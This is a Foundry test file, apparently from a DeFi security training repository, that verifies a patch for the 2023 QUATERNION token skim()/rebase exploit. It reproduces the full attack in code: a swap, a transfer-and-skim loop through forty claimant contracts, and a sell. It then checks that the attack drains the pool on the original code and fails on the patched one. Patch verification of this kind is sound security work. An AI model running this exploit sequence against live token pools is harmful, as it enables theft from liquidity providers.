// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the QUATERNION (QTN) skim()/rebase exploit (Jan 2023).
//
// The fix (patch/fix.diff): the buy branch of QUATERNION._transfer() calls
// rebasePlus(_reserveDraw(amount)) instead of rebasePlus(amount). The rebase is sized on
// the QTN the transfer takes out of the pair's stored Uniswap reserve (a swap output);
// skim() only pays out the surplus above the reserve, so it no longer mints supply.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-01-QTN_exp --match-path test/QTN_patch.sol -vv

interface IQTN {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETHLike {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
}

interface IRouterV2 {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPairV2 {
    function skim(address to) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IQTN constant QTN_TOKEN = IQTN(0xC9fa8F4CFd11559b50c5C7F6672B9eEa2757e1bd);
IWETHLike constant WETH_TOKEN = IWETHLike(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IRouterV2 constant ROUTER = IRouterV2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IPairV2 constant PAIR = IPairV2(0xA8208dA95869060cfD40a23eb11F2158639c829B);

/// The throwaway claimant from test/QTN_exp.sol.
contract QTNClaimant {
    function transferBack() external {
        QTN_TOKEN.transfer(msg.sender, QTN_TOKEN.balanceOf(address(this)));
    }
}

contract QTNPatchTest is Test {
    uint256 constant SEED = 2 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xc9fa8f4cfd11559b50c5c7f6672b9eea2757e1bd.hex";

    address[] claimants;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_430_212);
        vm.label(address(QTN_TOKEN), "QTN");
        vm.label(address(WETH_TOKEN), "WETH");
        vm.label(address(ROUTER), "Router");
        vm.label(address(PAIR), "Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(QTN_TOKEN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn, address to) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, to, block.timestamp);
    }

    /// The DeFiHackLabs attack from test/QTN_exp.sol, step for step (this contract is the
    /// attacker, as there). Returns the QTN bought, the QTN gathered back from the claimants
    /// and the supply growth caused by the transfer + skim() loop.
    function _attack() internal returns (uint256 bought, uint256 gathered, uint256 loopSupplyGrowth) {
        WETH_TOKEN.deposit{value: SEED}();
        WETH_TOKEN.approve(address(ROUTER), type(uint256).max);
        QTN_TOKEN.approve(address(ROUTER), type(uint256).max);

        _swap(address(WETH_TOKEN), address(QTN_TOKEN), SEED, address(this));
        bought = QTN_TOKEN.balanceOf(address(this));
        vm.warp(block.timestamp + 500); // _timeLimitFromLastBuy is 5 minutes

        uint256 supplyBefore = QTN_TOKEN.totalSupply();
        uint256 chunk = bought / 40;
        for (uint256 i; i < 40; ++i) {
            // CREATE2: the fork state already holds code at this contract's CREATE addresses.
            QTNClaimant c = new QTNClaimant{salt: bytes32(i)}();
            claimants.push(address(c));
            QTN_TOKEN.transfer(address(PAIR), chunk);
            PAIR.skim(address(c));
        }
        loopSupplyGrowth = QTN_TOKEN.totalSupply() - supplyBefore;
        vm.warp(block.timestamp + 500);

        for (uint256 i; i < 40; ++i) {
            (bool ok,) = claimants[i].call(abi.encodeWithSignature("transferBack()"));
            ok;
        }
        gathered = QTN_TOKEN.balanceOf(address(this));
        _swap(address(QTN_TOKEN), address(WETH_TOKEN), gathered, address(this));
    }

    /// Control: on the original code the skim() loop inflates QTN and drains the pair's WETH.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairWethBefore = WETH_TOKEN.balanceOf(address(PAIR));
        (uint256 bought, uint256 gathered, uint256 growth) = _attack();
        uint256 wethOut = WETH_TOKEN.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: QTN bought", bought, 18);
        emit log_named_decimal_uint("vulnerable: QTN gathered after skim loop", gathered, 18);
        emit log_named_decimal_uint("vulnerable: totalSupply minted by skim loop", growth, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH (seed 2)", wethOut, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH lost", pairWethBefore - WETH_TOKEN.balanceOf(address(PAIR)), 18);
        assertGt(growth, 0, "skim() rebases on the original code");
        assertGt(gathered, bought, "claimant balances inflated");
        assertGt(wethOut, SEED, "attacker profits");
    }

    /// The patched token: the same attack mints nothing, gathers back what it sent and loses money.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH_TOKEN.balanceOf(address(PAIR));
        (uint256 bought, uint256 gathered, uint256 growth) = _attack();
        uint256 wethOut = WETH_TOKEN.balanceOf(address(this));
        emit log_named_decimal_uint("patched: QTN bought", bought, 18);
        emit log_named_decimal_uint("patched: QTN gathered after skim loop", gathered, 18);
        emit log_named_decimal_uint("patched: totalSupply minted by skim loop", growth, 18);
        emit log_named_decimal_uint("patched: attacker WETH (seed 2)", wethOut, 18);
        emit log_named_decimal_uint("patched: pair WETH after - before", WETH_TOKEN.balanceOf(address(PAIR)) - pairWethBefore, 18);
        assertEq(growth, 0, "skim() must not rebase");
        assertLe(gathered, bought, "no QTN created");
        assertLt(wethOut, SEED, "attacker must not profit");
        assertGe(WETH_TOKEN.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
    }

    /// A real swap buy still rebases by amount/5, and the buyer can sell after the cooldown.
    function test_patched_swapBuyStillRebasesAndSells() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 0.01 ether);
        vm.startPrank(alice);
        WETH_TOKEN.deposit{value: 0.01 ether}();
        WETH_TOKEN.approve(address(ROUTER), type(uint256).max);
        QTN_TOKEN.approve(address(ROUTER), type(uint256).max);

        uint256 supplyBefore = QTN_TOKEN.totalSupply();
        uint256 pairQtnBefore = QTN_TOKEN.balanceOf(address(PAIR));
        _swap(address(WETH_TOKEN), address(QTN_TOKEN), 0.01 ether, alice);
        uint256 paidOut = pairQtnBefore - QTN_TOKEN.balanceOf(address(PAIR));
        emit log_named_decimal_uint("patched: QTN paid out by the swap", paidOut, 18);
        emit log_named_decimal_uint("patched: totalSupply growth", QTN_TOKEN.totalSupply() - supplyBefore, 18);
        assertGt(paidOut, 0);
        assertEq(QTN_TOKEN.totalSupply() - supplyBefore, paidOut / 5, "swap buy rebases by amount/5");

        vm.warp(block.timestamp + 6 minutes);
        uint256 qtn = QTN_TOKEN.balanceOf(alice);
        _swap(address(QTN_TOKEN), address(WETH_TOKEN), qtn, alice);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice WETH after selling", WETH_TOKEN.balanceOf(alice), 18);
        assertEq(QTN_TOKEN.balanceOf(alice), 0);
        assertGt(WETH_TOKEN.balanceOf(alice), 0, "sell works");
    }

    receive() external payable {}
}
